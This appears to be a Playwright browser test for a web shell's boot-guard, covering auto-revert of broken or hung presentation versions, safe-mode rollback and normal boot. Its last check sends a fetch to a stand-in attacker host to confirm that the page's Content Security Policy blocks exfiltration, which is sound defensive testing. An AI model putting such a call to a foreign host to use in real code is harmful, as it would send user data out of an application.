// S5 Phase 2 — prove the kernel's presentation boot-guard: a broken active version
// auto-reverts to the baseline, a hung version times out and reverts, and ?safe shows the
// kernel safe-mode UI whose rollback restores a working shell. Runs a real browser against a
// test orchestrator (same harness as shell-smoke).
import { ISO_ENV } from "./iso.mjs";
import { chromium } from "playwright";
import { spawn } from "node:child_process";
import { fileURLToPath } from "node:url";
import { rmSync, mkdirSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { homedir } from "node:os";

const HOST_WEB = fileURLToPath(new URL("..", import.meta.url));
const ORCH = fileURLToPath(new URL("../../orchestrator", import.meta.url));
// The node that runs this script (its prefix also holds jco) — never a path from one machine.
const JCO = process.execPath.replace(/\/bin\/node$/, "");
const WEB_PORT = 8795,
  ORCH_PORT = 8894,
  DB = "/tmp/pai-s5-recovery.db";
rmSync(DB, { force: true });
// A version that loads fine and never calls OS.ready(): served by this run's orchestrator, like a real one.
const STALL_URL = `http://localhost:${ORCH_PORT}/presentations/stall/stall.js`;
mkdirSync(join(ISO_ENV.PAI_DATA_DIR, "registry", "presentations", "stall"), { recursive: true });
writeFileSync(
  join(ISO_ENV.PAI_DATA_DIR, "registry", "presentations", "stall", "stall.js"),
  "// loads, and never calls OS.ready()\nexport {};\n",
);

const orch = spawn(`${JCO}/bin/node`, ["run.mjs"], {
  cwd: ORCH,
  env: {
    ...process.env,
    ...ISO_ENV,
    PORT: String(ORCH_PORT),
    PAI_DB: DB,
    PAI_NO_SERVICES: "1",
    PAI_DEVICE_PUB: "/tmp/pai-s5-recovery.pub",
    PATH: `${JCO}/bin:${process.env.PATH}`,
  },
});
orch.stderr.on("data", () => {});
await new Promise((res, rej) => {
  const t = setTimeout(() => rej(new Error("orch timeout")), 8000);
  orch.stdout.on("data", (d) => d.toString().includes("orchestrator on") && (clearTimeout(t), res()));
});

const web = spawn("node", ["serve.mjs", String(WEB_PORT)], { cwd: HOST_WEB });
await new Promise((res, rej) => {
  const t = setTimeout(() => rej(new Error("web timeout")), 5000);
  web.stdout.on("data", (d) => d.toString().includes("serving at") && (clearTimeout(t), res()));
});

const results = [];
const check = (n, c, e = "") => {
  results.push(!!c);
  console.log(`${c ? "ok  " : "FAIL"}  ${n}${e ? "  — " + e : ""}`);
};

const browser = await chromium.launch({ channel: "chrome", headless: true });
const URL_BASE = `http://localhost:${WEB_PORT}`;

// Seed localStorage (orchUrl + a scenario) before any app code runs, then load.
const freshPage = async (seed) => {
  const ctx = await browser.newContext({ viewport: { width: 1000, height: 700 } });
  await ctx.addInitScript(
    (s) => {
      try {
        // addInitScript runs on EVERY load incl. reloads — so seed the scenario pointer ONLY
        // if absent, or it would clobber the kernel's auto-revert on the post-failure reload.
        localStorage.setItem("orchUrl", s.orch);
        localStorage.setItem("pres.readyMs", "1800"); // short timeout so the hung case is quick
        if (s.versions && !localStorage.getItem("pres.versions")) localStorage.setItem("pres.versions", JSON.stringify(s.versions));
        if (s.active && !localStorage.getItem("pres.active")) localStorage.setItem("pres.active", JSON.stringify(s.active));
      } catch {}
    },
    { orch: `http://localhost:${ORCH_PORT}`, ...seed },
  );
  return ctx;
};
const bootedToBaseline = async (page) => {
  // The real shell rendered (command bar + a workspace rail) AND the pointer is baseline.
  await page.locator(".rail .wsitem").first().waitFor({ timeout: 12000 });
  const active = await page.evaluate(() => JSON.parse(localStorage.getItem("pres.active") || '"baseline"'));
  const bar = await page.locator("#say-input").count();
  return { ok: active === "baseline" && bar === 1, active };
};

try {
  // 1) A broken active version (URL 404s) → script-load error → auto-revert to baseline.
  {
    const ctx = await freshPage({
      versions: [{ id: "broken", label: "Broken", status: "unknown", origin: "test", url: "js/__does_not_exist__.js" }],
      active: "broken",
    });
    const page = await ctx.newPage();
    await page.goto(URL_BASE, { waitUntil: "load" });
    const r = await bootedToBaseline(page).catch((e) => ({ ok: false, active: String(e).split("\n")[0] }));
    check("broken version (404) auto-reverts to baseline", r.ok, `active=${r.active}`);
    await ctx.close();
  }

  // 2) A version that loads but never calls OS.ready() → ready-timeout → auto-revert.
  {
    const ctx = await freshPage({
      versions: [{ id: "stall", label: "Stall", status: "unknown", origin: "test", url: STALL_URL }],
      active: "stall",
    });
    const page = await ctx.newPage();
    let stallServed = 0;
    page.on("response", (r) => {
      if (r.url() === STALL_URL) stallServed = r.status();
    });
    await page.goto(URL_BASE, { waitUntil: "load" });
    const r = await bootedToBaseline(page).catch((e) => ({ ok: false, active: String(e).split("\n")[0] }));
    // It must have LOADED (200) and then hung: served from a folder the web server no longer serves, it was a
    // second 404 and this check passed for the reason of the first one.
    check(
      "hung version (no ready) times out → reverts to baseline",
      r.ok && stallServed === 200,
      `active=${r.active} served=${stallServed}`,
    );
    await ctx.close();
  }

  // 3) ?safe shows the kernel safe-mode UI; its rollback restores the baseline shell.
  {
    const ctx = await freshPage({});
    const page = await ctx.newPage();
    await page.goto(URL_BASE + "/?safe", { waitUntil: "load" });
    const heading = await page
      .getByText("Safe mode")
      .first()
      .isVisible()
      .catch(() => false);
    check("?safe renders the kernel safe-mode screen", heading);
    const useBtn = page.getByRole("button", { name: "Use this version" }).first();
    const hasRollback = (await useBtn.count()) > 0;
    check("safe-mode offers a rollback to a good version", hasRollback);
    if (hasRollback) {
      await useBtn.click();
      await page.locator(".rail .wsitem").first().waitFor({ timeout: 12000 });
      const url = page.url();
      check("rollback boots the real shell (and drops ?safe)", !url.includes("safe"), url);
    } else check("rollback boots the real shell (and drops ?safe)", false, "no button");
    await ctx.close();
  }

  // 4) Normal boot (no scenario) still reaches the real shell via the kernel indirection.
  {
    const ctx = await freshPage({});
    const page = await ctx.newPage();
    await page.goto(URL_BASE, { waitUntil: "load" });
    const r = await bootedToBaseline(page).catch((e) => ({ ok: false, active: String(e).split("\n")[0] }));
    check("normal boot reaches the shell through boot.js → OS.boot", r.ok, `active=${r.active}`);
    await ctx.close();
  }

  // 5) The CSP connect-src lock actually BLOCKS exfiltration to a foreign host (the security
  // property, not just "didn't break"). A blocked connect fires securitypolicyviolation with
  // violatedDirective "connect-src"; an unlocked page would attempt the network instead.
  {
    const ctx = await freshPage({});
    const page = await ctx.newPage();
    await page.goto(URL_BASE, { waitUntil: "load" });
    await page.locator(".rail .wsitem").first().waitFor({ timeout: 12000 });
    const blocked = await page.evaluate(
      () =>
        new Promise((resolve) => {
          const onViol = (e) => {
            if (e.violatedDirective && e.violatedDirective.indexOf("connect-src") === 0) {
              document.removeEventListener("securitypolicyviolation", onViol);
              resolve(true);
            }
          };
          document.addEventListener("securitypolicyviolation", onViol);
          try {
            fetch("http://evil.example.com:9/x").catch(() => {});
          } catch {}
          setTimeout(() => resolve(false), 2500);
        }),
    );
    check("CSP connect-src blocks exfil to a foreign host", blocked);
    await ctx.close();
  }
} catch (e) {
  check("exception", false, String(e).split("\n")[0]);
} finally {
  await browser.close();
  web.kill();
  orch.kill();
  rmSync(DB, { force: true });
  rmSync("/tmp/pai-s5-recovery.pub", { force: true });
}
const failed = results.filter((r) => !r).length;
console.log(`\n${results.length - failed}/${results.length} checks passed`);
process.exit(failed ? 1 : 0);
